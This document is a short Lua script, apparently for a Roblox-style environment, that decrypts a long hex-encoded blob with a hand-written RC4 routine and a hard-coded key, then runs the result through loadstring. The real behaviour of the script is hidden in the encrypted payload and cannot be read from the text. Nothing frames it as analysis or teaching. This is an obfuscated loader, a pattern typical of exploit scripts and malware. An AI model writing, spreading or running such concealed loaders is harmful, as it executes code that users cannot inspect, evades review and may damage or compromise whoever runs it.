--[[ ⚓ El Capitan on top ]]
local k="50eb3fad90876c3cc8416cbeffef2e71195a1e713568a8bfc485619aed2c0dfd"
local d="15d0e7e7f3f31b511b131a555483397ebfeeb57f556140b20cda7f2e3ec3b3c85cbe6c08c1a1b272d155f6f3d6b038fd6bb97244446cbcb4bfad3ebc4099b1a5cdc66dbf37f2273c9964ee90f23f605e7b986635a9ca815b3e37c1386db7a2849405316c44623ccac89db0bb86368cd61adf8650290bd720ed7b108c964fe9f16a2ad73ddadc48998113959701b2cbe0abc7dc9491fd3424ce87303525d892e32b611f81794c408bbd6a2a410090ff080276b8bbfd7154d7732fa76e74398771d27f2ae53fe299132e2a1dfcc9daa345ab74fb3eabc05e3106a16492818f123bca39762d6543bd42b354d3b7e06eeef7e17cdf74e96861d12b86ac0df684f77e459b01b7b922902800fb79b051c219ea579ed131f9eeab51c95a89a48acfe7b0cce31641d357a485c68e8d0f4f534599381ecb8c6477632ad6f63a1219767b750e79e492118ceed505441304ec8f2d78e3a525ee210ef979bf9b455980b45727285698d23dba6265fb469010bb1913c8daa5a647b88eeca2ecd99fd7c0d56882e1721972678853e6"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
